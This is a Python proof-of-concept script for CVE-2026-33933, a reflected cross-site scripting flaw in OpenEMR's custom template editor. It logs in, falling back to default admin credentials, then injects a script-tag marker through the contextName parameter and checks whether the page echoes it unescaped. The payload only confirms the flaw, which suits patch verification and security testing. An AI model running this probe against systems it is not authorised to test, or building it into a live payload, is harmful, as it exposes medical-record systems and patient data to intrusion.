#!/usr/bin/env python3
"""
CVE-2026-33933 - OpenEMR Custom Template Editor Reflected XSS.
Synthesized PoC, confirm-only (checks unescaped reflection of a marker).
Exit: 0 confirmed, 2 not confirmed, 3 env error.
"""
import argparse, sys, urllib3
urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)
try:
    import requests
except ImportError:
    print("Error: requests library required.", file=sys.stderr); sys.exit(3)

MARKER = "amender99<script>amenderXSS</script>"

def authenticate(s, target, user, password, site):
    url = f"{target}/interface/main/main_screen.php?auth=login&site={site}"
    data = {"new_login_session_management":"1","authProvider":"Default",
            "authUser":user,"clearPass":password,"languageChoice":"1"}
    try:
        r = s.post(url, data=data, verify=False, allow_redirects=True, timeout=30)
    except requests.RequestException as e:
        print(f"Connection error during authentication: {e}", file=sys.stderr); sys.exit(3)
    if "login_screen.php" in r.url or "error=1" in r.url or r.status_code != 200:
        print("Authentication failed", file=sys.stderr); sys.exit(2)

def main():
    p = argparse.ArgumentParser()
    p.add_argument("--target","-t",required=True)
    p.add_argument("--user","-u",default="admin")
    p.add_argument("--password","-p","-P",default="pass")
    p.add_argument("--site","-s",default="default")
    p.add_argument("--probe-file","-f",dest="probe",default=MARKER)
    a = p.parse_args()
    target = a.target.rstrip("/")
    payload = a.probe if ("<script>amenderXSS</script>" in a.probe) else MARKER
    s = requests.Session()
    s.headers.update({"User-Agent":"Mozilla/5.0"})
    print(f"[*] Target: {target}  User: {a.user}")
    print("[*] Authenticating..."); authenticate(s,target,a.user,a.password,a.site)
    print("[+] Login request accepted")
    url = f"{target}/library/custom_template/custom_template.php"
    # contextName is echoed into an <h3> when no matching customlists row exists;
    # the editor page also expects type=text.
    params = {"type": "text", "contextName": payload}
    print(f"[*] Injecting XSS marker via contextName at {url}")
    try:
        r = s.get(url, params=params, verify=False, allow_redirects=True, timeout=30)
    except requests.RequestException as e:
        print(f"Connection error: {e}", file=sys.stderr); sys.exit(3)
    body = r.text
    print(f"[*] Status: {r.status_code}  Length: {len(body)} bytes  URL: {r.url}")
    idx = body.find("<script>amenderXSS</script>")
    if idx != -1:
        print("="*60); print(body[max(0,idx-120):idx+120]); print("="*60)
        print("[+] CONFIRMED: marker reflected unescaped (raw <script> present)")
        print("[+] CVE-2026-33933 reflected XSS confirmed!"); sys.exit(0)
    if "&lt;script&gt;amenderXSS" in body:
        print("[-] NOT CONFIRMED: marker present but HTML-escaped (patched)"); sys.exit(2)
    if "login_screen.php" in body or "login.php" in body:
        print("[-] NOT CONFIRMED: endpoint returned a login redirect (session not authenticated)"); sys.exit(2)
    print("[*] Response excerpt:"); print(body[:500])
    print("[-] NOT CONFIRMED: marker not reflected"); sys.exit(2)

if __name__ == "__main__":
    main()
